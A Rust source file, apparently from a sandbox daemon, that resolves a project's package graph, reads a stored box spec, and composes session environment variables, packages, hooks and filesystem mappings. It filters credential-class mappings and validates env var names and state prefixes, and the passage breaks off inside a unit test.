//! Free helpers that assemble the daemon-side composables for a
//! `CreateSession` request.
//!
//! The three pipeline stages sit here rather than on `BoxManager`
//! so each can be unit-tested in isolation without spinning the
//! actor mainloop:
//! - [`resolve_project_ctx_and_graph`] parses the client's project
//!   `minimal.toml` and resolves its graph.
//! - [`build_composables`] derives the [`ProjectComposable`] and
//!   per-package [`PackageComposable`]s from that resolution.
//! - [`run_composer`] drives [`SessionComposer::add`] +
//!   [`SessionComposer::compose`], pre-mapping every failure to
//!   [`InvalidInput`].
//!
//! [`ProjectComposable`]: mfile::ProjectComposable
//! [`PackageComposable`]: mfile::PackageComposable
//! [`SessionComposer::add`]: boxes::daemon::composer::SessionComposer::add
//! [`SessionComposer::compose`]: boxes::daemon::composer::SessionComposer::compose
//! [`InvalidInput`]: std::io::ErrorKind::InvalidInput

use std::sync::Arc;

// The env-mapping attrs are decoded into `graph`'s typed representation
// rather than read out of `AttrValue` here, so this path and the
// package-attribute path in `graph::SetupForPackages` classify an entry
// through one definition instead of two string comparisons. The regression
// guard on this side is `credential_class_fs_mappings_are_filtered_out`
// below.
use boxes::{
    SessionId,
    core::compose::ComposeOptions,
    core::primitives::{Patches, StrictVarName, VarValue},
    daemon::composer::{ComposeOutcome, SessionComposer},
    wire::{
        primitives::{WireProvenancedHook, WireSource},
        request::{WireBoxEntry, WireContribution},
    },
};
use graph::{EnvFsMapping, EnvMappingClass, EnvMappingKind};
use paths::DaemonAbsPath;

/// The runtime-env attrs a package can declare on
/// `BuildSpec.attrs`. See
/// [`extract_package_attrs`] for the extraction rules — in
/// particular, `class = 'Credential` mappings are dropped (with a
/// warn naming the package) pending the future secrets strategy.
#[derive(Debug)]
struct PackageAttrs {
    state_wiring: Vec<mfile::StateWiring>,
    /// Typed fs mappings pulled off `env_dir_mappings` /
    /// `env_file_mappings` (post credential filter). `Dir` for the
    /// former, `File` for the latter — [`mfile::PackageComposable::contribute`]
    /// shapes the walk pattern per variant.
    fs_mappings: Vec<mfile::PackageFsMapping>,
}

/// Read the runtime-env attrs off a package's `BuildSpec.attrs`
/// into domain-typed pieces for [`mfile::PackageComposable`].
///
/// Credential-class mappings are dropped (see `TODO(secrets)`);
/// `read_only` is ignored (minimal is copy-based). An entry that
/// doesn't decode is an error, not a skip: this extractor feeds a
/// credential filter, so an entry nobody can classify must never
/// reach the session.
fn extract_package_attrs(b: &graph::BuildSpec) -> Result<PackageAttrs, std::io::Error> {
    Ok(PackageAttrs {
        state_wiring: extract_state_wiring(b)?,
        fs_mappings: extract_fs_mappings(b)?,
    })
}

fn extract_state_wiring(b: &graph::BuildSpec) -> Result<Vec<mfile::StateWiring>, std::io::Error> {
    let Some(wiring) = b.attrs.get("env_state_wiring") else {
        return Ok(Vec::new());
    };
    attr_entries(wiring)
        .into_iter()
        .filter_map(|entry| {
            let m = entry.as_map()?;
            let env_var = m.get("env_var")?.as_string()?.clone();
            let prefix = m.get("prefix")?.as_string()?.clone();
            Some(mfile::StateWiring { env_var, prefix })
        })
        .map(|w| {
            // The prefix is joined onto the state dir and sent to the shell
            // helpers, so it has to be one directory name. The same rule
            // (`mfile::is_state_prefix`) and the same text guard the task
            // path in `graph::SetupForPackages`. It holds for any spec, also
            // one that no Nickel contract has checked.
            if !mfile::is_state_prefix(&w.prefix) {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::InvalidData,
                    mfile::state_prefix_refusal(&b.name, &w.prefix),
                ));
            }
            // The composition path exports the same names to the session
            // shell that the task path does; a non-identifier name would
            // be evaluated by the helper's `set_env` branch (bash runs
            // array-subscript arithmetic inside a `declare`d name). The
            // nickel contract rejects such a name at parse time; this
            // re-check covers specs that arrive without it, with the
            // graph's text.
            if !graph::is_valid_env_var_name(&w.env_var) {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::InvalidData,
                    graph::env_var_refusal(&b.name, &w.env_var),
                ));
            }
            Ok(w)
        })
        .collect()
}

fn extract_fs_mappings(
    b: &graph::BuildSpec,
) -> Result<Vec<mfile::PackageFsMapping>, std::io::Error> {
    // TODO(secrets): `class = 'Credential` mappings are filtered
    // out here rather than routed through a separate secrets
    // channel. When the secrets strategy lands, teach this
    // extractor to emit them via that channel; today they simply
    // aren't seen by the sandbox on the composition path.
    //
    // Dir mappings get shaped into a recursive glob downstream by
    // [`mfile::PackageComposable::contribute`]; here we just tag the
    // variant so that logic can distinguish them from single-file
    // mappings.
    let mut out = Vec::new();
    for mapping in EnvFsMapping::decode_all(b)? {
        // Normalize the path: trim trailing slashes so a package
        // declaration like `~/.claude/` gives the same mapping as
        // `~/.claude`, and reject the pathological cases (empty, or
        // a bare `/`) so a walker rooted at filesystem root can
        // never reach the client.
        let path = mapping.path.trim_end_matches('/').to_owned();
        if path.is_empty() {
            tracing::warn!(
                package = %b.name,
                attr = %mapping.kind.attr(),
                "dropping fs mapping with empty or root path; the walker \
                 would otherwise be rooted at the filesystem root",
            );
            continue;
        }
        // The two filters differ in what they do with the entry:
        // - Credential-class drops the entry entirely (with a warn
        //   naming the package + path).
        // - read_only=true keeps the entry (the mapping still
        //   reaches the sandbox) but warns that the flag was
        //   ignored, since minimal is copy-based and there's no
        //   read-only enforcement to apply.
        // Both warn so an operator reading daemon logs sees exactly
        // which package's mapping had its declared intent altered.
        if mapping.class == EnvMappingClass::Credential {
            tracing::warn!(
                package = %b.name,
                path = %path,
                "dropping Credential-class fs mapping from session composition; \
                 the secrets strategy is deferred, so credentials do not reach the \
                 session sandbox via the composition path",
            );
            continue;
        }
        if mapping.read_only {
            tracing::warn!(
                package = %b.name,
                path = %path,
                "ignoring `read_only = true` on fs mapping; minimal is copy-based \
                 and the resulting sandbox file is writable regardless of the \
                 package author's declared intent",
            );
        }
        out.push(match mapping.kind {
            EnvMappingKind::Dir => mfile::PackageFsMapping::Dir { path },
            EnvMappingKind::File => mfile::PackageFsMapping::File { path },
        });
    }
    Ok(out)
}

/// Normalize the list-or-single-map wire shape into a slice of
/// entry `AttrValue`s.
fn attr_entries(v: &graph::AttrValue) -> Vec<&graph::AttrValue> {
    match v {
        graph::AttrValue::List(l) => l.iter().collect(),
        graph::AttrValue::Map(_) => vec![v],
        _ => Vec::new(),
    }
}

/// Outcome of resolving the client's project mfile + graph at
/// `CreateSession` time.
///
/// Two variants make the reachable states explicit: no mfile, or
/// both mfile and graph. The unreachable `(None, Some)` shape is
/// impossible by construction — hence an enum rather than a tuple.
///
/// [`mctx::Context`] and [`graph::Graph`] are boxed to keep the
/// enum's size closer to the smaller variant — both run into the
/// several-hundred-bytes range.
pub(crate) enum ProjectResolution {
    /// No project `minimal.toml` visible (missing on disk, or on
    /// DM1 the daemon can't reach the host path). Project +
    /// package contributions are empty.
    NoMFile,
    /// Mfile parsed and graph resolved. Both project- and
    /// package-scoped contributions can land.
    Full(Box<mctx::Context>, Box<graph::Graph>),
}

/// Parse the client's project `minimal.toml` and resolve its graph.
/// A missing mfile yields [`ProjectResolution::NoMFile`]. Any other
/// mfile error, and a graph that does not resolve, are returned as
/// `InvalidInput`, so activation fails rather than dropping every
/// package contribution.
#[tracing::instrument(level = "info", name = "compose.resolve_project", skip_all, fields(project_path = %project_path))]
pub(crate) fn resolve_project_ctx_and_graph(
    daemon_ctx: &Arc<mctx::DaemonContext>,
    project_path: &DaemonAbsPath,
) -> Result<ProjectResolution, std::io::Error> {
    // The daemon reads the project mfile off its *own* workspace copy,
    // populated by the client's `WorkspaceFilesTarZst` upload between
    // `CreateSession` and `ConfigureLoadout`. Not from the client's
    // filesystem — `project_path` in the record names a location on
    // the client, but this is a `DaemonAbsPath` pointing at the
    // session's daemon-side workspace tree, so `find_mfile` reads
    // from a filesystem the daemon actually has (works on every
    // deployment model, including DM1 where the daemon lives inside
    // a VM).
    //
    // The full workspace tree is needed because
    // [`graph_from_all_packages`] walks the mfile chain — local
    // `packages/*.ncl`, `stacks/*.ncl`, and `profiles/*.ncl` all
    // contribute to graph construction and have to be on disk when
    // this runs.
    //
    // The box controls that tree, so the mfile is read beneath it: a
    // `minimal.toml` that links out of the workspace is refused.
    let project_path_std = project_path.as_utf8_path().as_std_path().to_path_buf();
    let mfile = match mctx::MFileSearchStrategy::Within(project_path_std.clone()).find_mfile() {
        Ok(m) => m,
        Err(mctx::Error::MFile(mfile::Error::NotFound)) => {
            tracing::debug!(
                project_path = %project_path,
                "no project mfile at workspace root; project contribution will be empty",
            );
            return Ok(ProjectResolution::NoMFile);
        }
        Err(e) => {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidInput,
                format!("loading project mfile at {project_path}: {e}"),
            ));
        }
    };
    let mut ctx = mctx::Context::from_daemon(Arc::clone(daemon_ctx), mfile);
    ctx.confine_mfile_edits_to(project_path_std);
    let graph = {
        let _g = tracing::info_span!("compose.graph_from_all_packages").entered();
        ctx.graph_from_all_packages()
    };
    match graph {
        Ok(graph) => Ok(ProjectResolution::Full(Box::new(ctx), Box::new(graph))),
        Err(e) => Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            format!("resolving the package graph for {project_path}: {e}"),
        )),
    }
}

/// Fold stack-declared env vars into `session`, dropping any that
/// already have a session-declared entry. Strict-POSIX names land
/// in `vars`, lenient names in `vars_lenient`, anything else is
/// warned and skipped. `stack_name` appears only in that warning.
fn fold_stack_vars_into_session<'a, I>(
    session: &mut mfile::Session,
    stack_name: &str,
    build_env_vars: I,
) where
    I: IntoIterator<Item = (&'a String, &'a mfile::EnvVarValue)>,
{
    for (name, mfile_val) in build_env_vars {
        let value = match mfile_val {
            mfile::EnvVarValue::Value(v) => boxes::core::primitives::VarValue::specified(v.clone()),
            mfile::EnvVarValue::Inherit => boxes::core::primitives::VarValue::Inherit,
        };
        if let Ok(strict) = boxes::core::primitives::StrictVarName::try_new(name.clone()) {
            session.vars.entry(strict).or_insert(value);
        } else if let Ok(entry) =
            boxes::core::primitives::LenientVarEntry::try_new(name.as_str(), value)
        {
            let already_present = session
                .vars_lenient
                .iter()
                .any(|existing| existing.name() == entry.name());
            if !already_present {
                session.vars_lenient.push(entry);
            }
        } else {
            tracing::warn!(
                stack = %stack_name,
                var = %name,
                "skipping stack build_env_var: name is neither strict nor lenient POSIX-shaped",
            );
        }
    }
}

/// Build the daemon-side composables for this session:
/// - A [`mfile::ProjectComposable`] unioning `[session]`, `[stack]`
///   additions, and the graph-level [`graph::Stack`]'s own
///   packages/env-vars. Session-declared entries win on conflict.
///   Graph-Stack material is only available on
///   [`ProjectResolution::Full`].
/// - One [`mfile::PackageComposable`] per package in the transitive
///   runtime closure of `(client requested_packages ∪ project
///   packages)` that contributes at least one `env_state_wiring` or
///   fs-mapping entry.
///
/// BSR-resolution failures are logged at debug and yield an empty
/// package-composables list; the client's wire contribution still
/// lands.
pub(crate) fn build_composables(
    project_path: &DaemonAbsPath,
    declared_path: &paths::HostAbsPath,
    resolution: &ProjectResolution,
    contribution: &WireContribution,
    hooks_enabled: bool,
) -> Result<
    (
        Option<mfile::ProjectComposable>,
        Vec<mfile::PackageComposable>,
    ),
    std::io::Error,
> {
    // The project composable needs the mfile; the package
    // composables need both the mfile (for the project's own
    // package list) and the graph (for closure resolution).
    let (ctx, graph) = match resolution {
        ProjectResolution::NoMFile => return Ok((None, Vec::new())),
        ProjectResolution::Full(ctx, graph) => (ctx.as_ref(), graph.as_ref()),
    };
    let mfile = ctx.minimal_file();

    // The graph-level `Stack` this project references by name, if
    // the mfile names one. Contributes its own `build_packages`,
    // `runtime_packages`, and `build_env_vars` alongside the
    // mfile-side session/stack material.
    let graph_stack = mfile.stack.as_ref().and_then(|s| graph.stack(&s.name));

    // The complete set of packages this project asks to be in every
    // session it activates: explicit `[session] packages` unioned
    // with both `[stack] build_packages`/`runtime_packages` (mfile
    // side) and the graph-level `Stack`'s own build/runtime lists.
    // `BTreeSet` handles sort + dedup in one pass. Consumed twice
    // below — once folded into `top_level_names` for the closure
    // walk, once moved into the effective Session block so those
    // packages actually land in the sandbox.
    //
    // When the contribution carries the box's entry (BOX-068), the entry
    // is the only source of the project's `[session]` items. It is the
    // client's expanded entry, with the stored spec's lists written in
    // ([`compose_from_stored_spec`]), or one made from the stored spec. The client
    // already expanded a legacy `[session]` table into a session entry,
    // and a task entry must not inherit it. So `[session]` is not read
    // here, and the entry's own packages join the closure walk below.
    let entry = contribution.entry.as_deref();
    let session_table = if entry.is_some() {
        None
    } else {
        mfile.session.as_ref()
    };
    let project_declared_packages: std::collections::BTreeSet<String> = {
        let mut all = std::collections::BTreeSet::<String>::new();
        if let Some(s) = session_table {
            all.extend(s.packages.iter().cloned());
        }
        if let Some(stack) = mfile.stack.as_ref() {
            all.extend(stack.build_packages.iter().cloned());
            all.extend(stack.runtime_packages.iter().cloned());
        }
        if let Some(gstack) = graph_stack {
            all.extend(gstack.build_packages.iter().cloned());
            all.extend(gstack.runtime_packages.iter().cloned());
        }
        all
    };

    // Build the closure's top-level name set as a superset of
    // `project_declared_packages` extended by the client's request.
    // Again `BTreeSet` for one-pass sort + dedup.
    let top_level_names: Vec<String> = {
        let mut set = project_declared_packages.clone();
        set.extend(
            contribution
                .requested_packages
                .iter()
                .map(|p| p.name.clone()),
        );
        // An entry package gets its `env_state_wiring` and fs mappings,
        // the same as a `[session]` package. The composer adds the
        // package itself to the box when it reads the entry.
        if let Some(packages) = entry.and_then(|e| e.packages.as_ref()) {
            set.extend(packages.iter().cloned());
        }
        set.into_iter().collect()
    };

    // Synthesize the Session block ProjectComposable materializes.
    // Short-circuit when there's clearly nothing to contribute:
    // no project packages, no on-disk `[session]` block, no
    // graph-Stack `build_env_vars`. Skips the `mfile.session.clone()`
    // allocation on the common bare-mfile path.
    let has_material = !project_declared_packages.is_empty()
        || session_table.is_some_and(|s| !s.is_empty())
        || graph_stack.is_some_and(|g| !g.build_env_vars.is_empty());
    let project_composable = if !has_material {
        None
    } else {
        // Starts from the on-disk `[session]` block (or an empty
        // default, always when the client sent an entry), then folds in the union package list and any
        // graph-Stack `build_env_vars`. Session-declared vars win
        // over stack-inherited ones for the same name.
        let mut effective = session_table.cloned().unwrap_or_default();
        effective.packages = project_declared_packages.into_iter().collect();
        if let Some(gstack) = graph_stack {
            fold_stack_vars_into_session(&mut effective, &gstack.name, &gstack.build_env_vars);
        }
        // `--no-hooks`: drop the project's transition scripts before
        // they reach the composer. Cleared here, ahead of the
        // is-empty recheck below, so a `[session]` block whose only
        // material was hooks collapses to no composable at all
        // rather than an empty one.
        if !hooks_enabled {
            effective.lifecycle_hooks.clear();
        }
        // Post-fold recheck: every stack var could theoretically
        // fail both strict and lenient validation, leaving
        // `effective` empty despite the pre-check. Rare, but the
        // recheck is cheap.
        (!effective.is_empty()).then(|| {
            // The *declared* path, not the workspace this mfile was
            // read from. Provenance is identity, and the workspace is
            // per-session (`.../sessions/<id>/tree`) — stamping that
            // would give the same project a different identity on every
            // activation, which the hooks policy matches against and
            // every error message quotes back at the user.
            mfile::ProjectComposable::new(declared_path.clone().into(), effective)
        })
    };

    tracing::info!(
        project_path = %project_path,
        top_level_names = ?top_level_names,
        entry = ?entry.map(|e| e.name.as_str()),
        reads_session_table = session_table.is_some(),
        "compose: walking top-level packages for env_state_wiring + \
         env_dir/file_mappings",
    );
    // Resolve each top-level name individually rather than through
    // `top_level_names.as_bsrs(graph)`: that helper collects into a
    // `Result<Vec, _>` and short-circuits on the first unknown name,
    // so one project-declared package the graph doesn't happen to
    // know about (e.g. it lives in an upstream not fetched yet)
    // would silently drop every *other* package's contribution too
    // — no fs mappings, no state wiring, no prompts. Skipping the
    // unknown ones with a `warn!` keeps the known packages' fs
    // mappings flowing into the composer.
    let (resolved, unresolved): (Vec<_>, Vec<_>) = top_level_names
        .iter()
        .map(|n| (n, graph.by_name(n).copied()))
        .partition(|(_, bsr)| bsr.is_some());
    if !unresolved.is_empty() {
        let names: Vec<&str> = unresolved.iter().map(|(n, _)| n.as_str()).collect();
        tracing::warn!(
            project_path = %project_path,
            unresolved = ?names,
            "some declared packages are not present in the graph and will \
             contribute nothing (no env_state_wiring, no env_dir/file_mappings); \
             remaining top-level packages continue to be walked",
        );
    }
    let top_levels: Vec<graph::BuildSpecRef> =
        resolved.into_iter().filter_map(|(_, bsr)| bsr).collect();
    let mut package_composables = Vec::new();
    for bsr in graph::Transitives::for_toplevels(graph, top_levels, false).keys() {
        let Some(bs) = graph.get(bsr) else { continue };
        let PackageAttrs {
            state_wiring,
            fs_mappings,
        } = extract_package_attrs(bs)?;
        if state_wiring.is_empty() && fs_mappings.is_empty() {
            // Most packages have neither wiring nor mappings —
            // trace (not info) so a walk over a big transitive
            // closure doesn't flood the log, but do emit it so
            // it's clear a package was *considered* rather
            // than silently skipped.
            tracing::trace!(
                project_path = %project_path,
                package = %bs.name,
                "compose: package has no env_state_wiring or fs mappings; skipping",
            );
            continue;
        }
        tracing::info!(
            project_path = %project_path,
            package = %bs.name,
            state_wiring_len = state_wiring.len(),
            fs_mappings = ?fs_mappings,
            "compose: package contributes vars and/or patches",
        );
        package_composables.push(mfile::PackageComposable::new(
            bs.name.clone(),
            state_wiring,
            fs_mappings,
        ));
    }
    Ok((project_composable, package_composables))
}

/// What [`run_compose`] learned about the compose-time graph for the
/// finalize-time package check.
#[derive(Debug)]
pub(crate) struct ComposedGraph {
    /// The package names the graph declared.
    pub(crate) names: std::collections::HashSet<String>,
    /// The project's `[upstream]` pin, if it has one.
    pub(crate) pin: Option<crate::env::UpstreamPin>,
}

/// The full compose chain for a create flow: resolve the project,
/// build its composables, and run the composer. Synchronous and
/// potentially expensive (nickel evaluation, graph resolution) —
/// callers on an async runtime should wrap it in a blocking-safe
/// helper. Kept free of `.await`s so its non-`Send` intermediaries
/// ([`mctx::Context`], nickel-`Rc`-carrying errors) never cross one.
/// `project_path` is where the mfile is *read* from — the session's
/// daemon-side workspace. `declared_path` is where the project lives on
/// the user's machine, taken from the session record: the two are
/// different filesystems, and only the second is a stable identity for
/// the project (see [`build_composables`]).
///
/// Also returns the package names the compose-time graph declared —
/// `None` when the workspace had no mfile. Evaluating that graph is
/// among the most expensive steps of this chain, and the finalize-time
/// package check asks the same question of the same workspace:
/// handing the names back lets its caller answer from them instead of
/// evaluating the graph a second time. The project's `[upstream]` pin
/// rides along, so that check can name the commit it judged against.
pub(crate) fn run_compose(
    daemon_ctx: &Arc<mctx::DaemonContext>,
    project_path: &DaemonAbsPath,
    declared_path: &paths::HostAbsPath,
    contribution: WireContribution,
    hooks_enabled: bool,
) -> Result<(ComposeOutcome, Option<ComposedGraph>), std::io::Error> {
    let resolution = resolve_project_ctx_and_graph(daemon_ctx, project_path)?;
    let graph_names = match &resolution {
        ProjectResolution::NoMFile => None,
        ProjectResolution::Full(ctx, graph) => Some(ComposedGraph {
            names: graph.names().map(str::to_owned).collect(),
            pin: crate::env::UpstreamPin::of(ctx.minimal_file()),
        }),
    };
    // The stored spec is read before the composables are built, so the
    // packages it names join the closure walk, and an entry made from it
    // stops the daemon reading `[session]`, as a sent entry does.
    let mut contribution = contribution;
    if let Some(spec) = stored_spec_beside(project_path)? {
        compose_from_stored_spec(&mut contribution, declared_path, &spec, hooks_enabled);
    }
    let (project_composable, package_composables) = build_composables(
        project_path,
        declared_path,
        &resolution,
        &contribution,
        hooks_enabled,
    )?;
    let outcome = run_composer(contribution, project_composable, package_composables)?;
    Ok((outcome, graph_names))
}

/// The lists of the spec stored beside a box's workspace that the compose
/// reads, with the entry and the Box Type that the spec names (BOX-068).
/// Each list is `None` when the spec has no such key.
pub(crate) struct StoredSpec {
    /// The spec's `entry`.
    entry: String,
    /// The spec's `box.type`.
    box_type: String,
    /// The spec's `install.packages`, the selected loadouts' included.
    packages: Option<Vec<String>>,
    /// The spec's `env_vars`, the selected loadouts' included.
    env_vars: Option<std::collections::BTreeMap<StrictVarName, VarValue>>,
    /// The spec's `patches`, the selected loadouts' included.
    patches: Option<Patches>,
    /// The spec's `lifecycle_hooks`, each with its `declared_by` (BOX-179).
    hooks: Option<Vec<mfile::spec::SpecHook>>,
}

/// The spec stored beside the box's workspace, `project_path`: the
/// [`boxes::store::SPEC_FILE`] in the workspace's parent, the box's own
/// directory (BOX-068). `None` when the box stores no spec, or a spec with
/// none of the keys the compose reads.
///
/// It reads only the keys the compose uses: `v`, `entry`, `box.type`,
/// `install.packages`, `env_vars`, `patches` and `lifecycle_hooks`. A
/// stored spec also carries keys that other readers of the daemon read one
/// at a time, such as `io.exec_enabled`, `[[file_exports]]` and
/// `network.vpn_network_names`. A whole-spec parse refuses those keys, so it
/// is not used here.
///
/// # Errors
///
/// A stored spec that exists but cannot be read fails the compose, so the
/// box never composes from a source other than its stored spec. A stored
/// spec that is not JSON fails the compose with `InvalidInput`. So does a
/// spec with a key the compose reads that is not a v0 Box Spec, that names
/// no `entry` or `box.type`, or whose key does not read, such as a hook
/// with no valid `declared_by`.
fn stored_spec_beside(project_path: &DaemonAbsPath) -> Result<Option<StoredSpec>, std::io::Error> {
    let Some(dir) = project_path.as_utf8_path().parent() else {
        return Ok(None);
    };
    let path = dir.join(boxes::store::SPEC_FILE);
    let bytes = match std::fs::read(&path) {
        Ok(bytes) => bytes,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => {
            tracing::error!(spec_path = %path, error = %e, "could not read the stored box spec");
            return Err(std::io::Error::new(
                e.kind(),
                format!("reading the stored box spec at {path}: {e}"),
            ));
        }
    };
    stored_spec(&bytes).inspect_err(|e| {
        tracing::error!(spec_path = %path, error = %e, "the stored box spec is refused");
    })
}

/// The stored spec `bytes`, as [`stored_spec_beside`] reads them.
fn stored_spec(bytes: &[u8]) -> Result<Option<StoredSpec>, std::io::Error> {
    use serde_json_lenient::Value;
    let refused = |why: String| std::io::Error::new(std::io::ErrorKind::InvalidInput, why);
    let spec: Value = serde_json_lenient::from_slice(bytes)
        .map_err(|e| refused(format!("the stored box spec is not JSON: {e}")))?;
    let packages = spec.get("install").and_then(|i| i.get("packages"));
    let env_vars = spec.get("env_vars");
    let patches = spec.get("patches");
    let hooks = spec.get("lifecycle_hooks");
    if [packages, env_vars, patches, hooks]
        .iter()
        .all(Option::is_none)
    {
        return Ok(None);
    }
    let version = spec.get("v").and_then(Value::as_u64);
    if version != Some(u64::from(mfile::spec::BOX_SPEC_VERSION)) {
        return Err(refused(format!(
            "the stored box spec's version is not {}",
            mfile::spec::BOX_SPEC_VERSION
        )));
    }
    let text = |value: Option<&Value>, key: &str| {
        value
            .and_then(Value::as_str)
            .map(str::to_owned)
            .ok_or_else(|| refused(format!("the stored box spec has no {key}")))
    };
    fn read<T: serde::de::DeserializeOwned>(
        value: Option<&Value>,
        key: &str,
    ) -> Result<Option<T>, std::io::Error> {
        value
            .map(|v| {
                serde_json_lenient::from_value(v.clone()).map_err(|e| {
                    std::io::Error::new(
                        std::io::ErrorKind::InvalidInput,
                        format!("the stored box spec's {key}: {e}"),
                    )
                })
            })
            .transpose()
    }
    Ok(Some(StoredSpec {
        entry: text(spec.get("entry"), "entry")?,
        box_type: text(spec.get("box").and_then(|b| b.get("type")), "box.type")?,
        packages: read(packages, "install.packages")?,
        env_vars: read(env_vars, "env_vars")?,
        patches: read(patches, "patches")?,
        hooks: read(hooks, "lifecycle_hooks")?,
    }))
}

/// Composes the project's items from the stored spec, `stored`, not from
/// the lists of the entry the client sent (BOX-068, gominimal/minimal#3257).
/// It writes them into the contribution's entry, or into a new entry of
/// the spec's `entry` and `box.type` when the client sent none.
///
/// The stored spec does not say which `env_vars`, `patches` and packages a
/// loadout declared. The project's items are the stored items less the ones
/// the client's loadout contribution carries: a variable of the same name,
/// a patch whose `dest` holds a loadout patch file, and a package of the
/// same name. A loadout only adds names to the spec (BOX-180), and one that
/// sets a project variable to another value refuses the start (BOX-183), so
/// that difference is the project's part.
///
/// - `install.packages` adds to the entry's packages. A task's stored spec
///   names only its own table's packages, not the ones `[defaults]` adds.
/// - `env_vars` and `patches` replace the entry's list of that kind. While
///   a task create sends neither list (gominimal/minimal#3266), a list the
///   sent entry leaves out stays out.
/// - With hooks on, `lifecycle_hooks` gives the project's hooks, the ones
///   whose `declared_by` names the project, and every loadout's hooks, with
///   their loadout, in place of the contribution's loadout hooks.
///
/// A key the stored spec does not have leaves the entry's list as it is.
pub(crate) fn compose_from_stored_spec(
    contribution: &mut WireContribution,
    declared_path: &paths::HostAbsPath,
    stored: &StoredSpec,
    hooks_enabled: bool,
) {
    let is_loadout = |source: &WireSource| matches!(source, WireSource::UserLoadout { .. });
    let loadout_vars: std::collections::BTreeSet<&str> = contribution
        .vars
        .iter()
        .filter(|v| is_loadout(&v.source))
        .map(|v| v.var.name.as_str())
        .collect();
    let loadout_patch_files: Vec<&camino::Utf8Path> = contribution
        .patches
        .iter()
        .filter(|p| is_loadout(&p.source))
        .map(|p| p.patch.destination.as_utf8_path())
        .collect();
    let loadout_packages: std::collections::BTreeSet<&str> = contribution
        .requested_packages
        .iter()
        .filter(|p| is_loadout(&p.source))
        .map(|p| p.name.as_str())
        .collect();
    let project_packages: Option<Vec<String>> = stored.packages.as_ref().map(|packages| {
        packages
            .iter()
            .filter(|p| !loadout_packages.contains(p.as_str()))
            .cloned()
            .collect()
    });
    let project_vars = stored.env_vars.as_ref().map(|vars| {
        vars.iter()
            .filter(|(name, _)| !loadout_vars.contains(name.as_str()))
            .map(|(name, value)| (name.clone(), value.clone()))
            .collect::<std::collections::BTreeMap<_, _>>()
    });
    let project_patches = stored.patches.as_ref().map(|patches| {
        patches
            .iter()
            .filter(|patch| {
                let dest = patch.dest().as_sandbox_path().as_utf8_path();
                !loadout_patch_files
                    .iter()
                    .any(|file| file.starts_with(dest))
            })
            .cloned()
            .collect::<Patches>()
    });
    let hooks = stored.hooks.as_ref().filter(|_| hooks_enabled);
    let (project_hooks, loadout_hooks): (Vec<_>, Vec<_>) = hooks
        .into_iter()
        .flatten()
        .partition(|h| h.declared_by == mfile::spec::HookDeclarer::Project);
    tracing::info!(
        entry = %stored.entry,
        sent_entry = contribution.entry.is_some(),
        packages = ?project_packages.as_ref().map(Vec::len),
        env_vars = ?project_vars.as_ref().map(std::collections::BTreeMap::len),
        patches = ?project_patches.as_ref().map(Patches::len),
        project_hooks = hooks.map(|_| project_hooks.len()),
        loadout_hooks = hooks.map(|_| loadout_hooks.len()),
        "compose: the project's items come from the stored spec"
    );

    let sent = contribution.entry.is_some();
    let entry = contribution.entry.get_or_insert_with(|| {
        Box::new(WireBoxEntry::new(
            &stored.entry,
            &stored.box_type,
            declared_path.clone().into(),
        ))
    });
    if let Some(stored) = project_packages {
        let mut packages = stored;
        for package in entry.packages.take().into_iter().flatten() {
            if !packages.contains(&package) {
                packages.push(package);
            }
        }
        entry.packages = Some(packages);
    }
    if let Some(vars) = project_vars
        && (!sent || entry.env_vars.is_some())
    {
        entry.env_vars = Some(vars);
    }
    if let Some(patches) = project_patches
        && (!sent || entry.patches.is_some())
    {
        entry.patches = Some(patches);
    }
    if hooks.is_some() {
        entry.lifecycle_hooks = Some(project_hooks.into_iter().map(|h| h.hook.clone()).collect());
        contribution
            .lifecycle_hooks
            .retain(|h| !is_loadout(&h.source));
        contribution
            .lifecycle_hooks
            .extend(loadout_hooks.into_iter().filter_map(|h| {
                let mfile::spec::HookDeclarer::Loadout { name } = &h.declared_by else {
                    return None;
                };
                Some(WireProvenancedHook {
                    hook: h.hook.clone().into(),
                    source: WireSource::UserLoadout { name: name.clone() },
                })
            }));
    }
}

/// Assemble the [`SessionComposer`], `add()` the daemon-side
/// composables (which may fail on unresolvable-inherit vars,
/// malformed state_wiring, etc.), and drive
/// [`SessionComposer::compose`]. Every error is pre-mapped to
/// [`std::io::ErrorKind::InvalidInput`] with a contextualized
/// message so the async handler can propagate it verbatim.
pub(crate) fn run_composer(
    contribution: WireContribution,
    project_composable: Option<mfile::ProjectComposable>,
    package_composables: Vec<mfile::PackageComposable>,
) -> Result<ComposeOutcome, std::io::Error> {
    let mut composer = SessionComposer::new(contribution);
    if let Some(pc) = project_composable {
        composer.add(pc).map_err(|e| {
            std::io::Error::new(
                std::io::ErrorKind::InvalidInput,
                format!("project contribution failed: {e}"),
            )
        })?;
    }
    for pc in package_composables {
        let name = pc.package_name().to_string();
        composer.add(pc).map_err(|e| {
            std::io::Error::new(
                std::io::ErrorKind::InvalidInput,
                format!("package `{name}` contribution failed: {e}"),
            )
        })?;
    }
    composer
        .compose(SessionId::nil(), ComposeOptions::default())
        .map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidInput, e.to_string()))
}

#[cfg(test)]
mod tests {
    use super::*;
    use boxes::core::compose::Composable;
    use decode::Layer;
    use indoc::indoc;

    /// A package with `env_state_wiring` produces, via the
    /// composition path, the same env vars and `/state/<prefix>`
    /// state-dir set that the pre-composition
    /// [`graph::SetupForPackages::build`] path produced. Blocks a
    /// silent regression when Phase 3 flipped the session sandbox
    /// off the `SetupForPackages` output.
    ///
    /// Only env-vars and state-dirs are compared here — Phase 2
    /// (composition patches → sandbox) is still deferred, so the
    /// fs-mapping parity check waits until that lands. The
    /// composition side of that path is already exercised by
    /// `contribute_maps_fs_mappings_to_patches` in `mfile`.
    #[test]
    fn state_wiring_composition_matches_setup_for_packages() {
        let layer = Layer::new_for_test(
            indoc! {
                "
                let {BuildSpec, ..} = import \"minimal.ncl\" in
                {
                    name = \"go\",
                    build_deps = [],
                    cmd = \"\",
                    attrs.env_state_wiring = [
                      { env_var = \"GOCACHE\", prefix = \"gocache\" },
                      { env_var = \"GOMODCACHE\", prefix = \"gomodcache\" },
                    ],
                } | BuildSpec
                "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
